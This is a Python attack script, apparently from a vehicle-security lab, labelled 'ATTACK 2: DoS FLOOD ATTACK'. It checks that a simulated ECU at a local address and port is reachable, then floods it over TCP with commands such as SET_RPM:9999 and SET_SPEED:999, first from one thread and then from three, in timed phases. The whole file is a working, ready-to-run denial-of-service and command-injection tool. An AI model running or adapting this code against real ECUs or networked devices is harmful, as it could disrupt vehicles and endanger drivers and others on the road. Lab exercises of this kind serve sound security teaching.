"""
╔════════════════════════════════════════════════════════════════╗
║  ATTACK 2: DENIAL OF SERVICE (DoS) FLOOD ATTACK                ║
╚════════════════════════════════════════════════════════════════╝

This attack floods the ECU with rapid commands.
Watch the dashboard logs fill up with warnings!
"""

import socket
import time
import threading

ECU_IP = "192.168.4.1"
ECU_PORT = 9999

attack_count = 0
running = True


def print_banner():
    print("\n" + "=" * 60)
    print("   ATTACK 2: DoS FLOOD ATTACK")
    print("   Target: {}:{}".format(ECU_IP, ECU_PORT))
    print("=" * 60)


def flood_commands():
    """Send flood of commands"""
    global attack_count, running

    commands = [
        "SET_RPM:9999",
        "SET_SPEED:999",
        "SET_TEMP:999",
        "GET_DATA",
    ]

    while running:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            sock.connect((ECU_IP, ECU_PORT))

            for cmd in commands:
                if not running:
                    break
                sock.send((cmd + "\n").encode())
                attack_count += 1
                time.sleep(0.05)

            sock.close()
        except:
            pass


def run_attack():
    global attack_count, running

    print_banner()

    # Test connection
    print("[*] Testing connection...")
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        sock.connect((ECU_IP, ECU_PORT))
        sock.send(b"PING\n")
        sock.recv(1024)
        sock.close()
        print("[OK] Connected to ECU\n")
    except:
        print("[X] Cannot connect! Make sure you're on CAR_ECU_NET WiFi")
        return

    # Phase 1: Light attack
    print("=" * 50)
    print("PHASE 1: LIGHT FLOOD (10 seconds)")
    print("=" * 50)
    print("\n[*] Starting 1 attack thread...")

    attack_count = 0
    running = True

    t1 = threading.Thread(target=flood_commands)
    t1.start()

    for i in range(10):
        print("    [{:2}/10] Commands sent: {}".format(i + 1, attack_count))
        time.sleep(1)

    running = False
    t1.join()
    print("\n    Total Phase 1: {} commands\n".format(attack_count))
    time.sleep(2)

    # Phase 2: Medium attack
    print("=" * 50)
    print("PHASE 2: MEDIUM FLOOD (10 seconds)")
    print("=" * 50)
    print("\n[*] Starting 3 attack threads...")

    attack_count = 0
    running = True

    threads = []
    for i in range(3):
        t = threading.Thread(target=flood_commands)
        t.start()
        threads.append(t)

    for i in range(10):
        print("    [{:2}/10] Commands sent: {}".format(i + 1, attack_count))
        time.sleep(1)

    running = False
    for t in threads:
        t.join()
    print("\n    Total Phase 2: {} commands\n".format(attack_count))
    time.sleep(2)

    # Final
    print("=" * 50)
    print("ATTACK COMPLETE!")
    print("=" * 50)
    print("\nThe ECU was flooded with commands.")


if __name__ == "__main__":
    input("Press ENTER to start the DoS flood attack...")
    run_attack()
    input("\nPress ENTER to exit...")
